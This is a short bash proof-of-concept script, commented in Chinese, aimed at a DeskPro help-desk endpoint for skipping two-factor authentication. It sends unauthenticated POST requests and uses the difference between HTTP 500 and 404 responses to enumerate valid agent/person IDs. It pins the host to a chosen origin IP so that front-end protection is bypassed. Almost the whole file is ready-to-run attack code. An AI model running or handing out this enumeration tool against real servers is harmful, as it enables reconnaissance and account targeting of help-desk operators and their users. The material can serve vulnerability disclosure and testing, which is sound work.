#!/usr/bin/env bash
# DeskPro /agent-api/authenticate/two-factor/skip 未授权 Person ID 存在性 oracle
# 用法: ./deskpro_person_oracle.sh support.example.com 195.133.14.4 1 500
# 判据: HTTP 500 => Person 存在; HTTP 404 => 不存在(且回显内部模型类名)
# 前置: 无需任何 Cookie / Authorization
set -u
HOST="${1:?host}"
IP="${2:?origin ip}"
START="${3:-1}"
END="${4:-500}"
URL="https://${HOST}/agent-api/authenticate/two-factor/skip"

probe() {
  local id="$1"
  local resp code body
  resp=$(curl -sk --resolve "${HOST}:443:${IP}" \
    -X POST \
    -H 'Content-Type: application/json' \
    -H 'Accept: application/json' \
    -d "{\"agent_id\":${id},\"challenge\":\"x\",\"mode\":\"cookie\"}" \
    -w '\n%{http_code}' "$URL")
  code=$(printf '%s' "$resp" | tail -n1)
  body=$(printf '%s' "$resp" | sed '$d' | tr -d '\r')
  echo "[$id] HTTP $code  $body"
}

# 0) 基线: 缺字段应 422 (证明参数校验先于鉴权 => 无认证中间件)
echo "== baseline: empty body (expect 422 validation.required) =="
curl -sk --resolve "${HOST}:443:${IP}" -X POST \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -d '{}' -w '\nHTTP %{http_code}\n' "$URL"

# 1) 阴性对照: 不存在的 id 应 404 且回显模型类名
echo "== negative control: agent_id=999999 (expect 404 + internal model name) =="
probe 999999

# 2) 枚举
echo "== enumeration ${START}..${END} (500=exists, 404=absent) =="
for id in $(seq "${START}" "${END}"); do
  probe "$id"
  sleep 2
done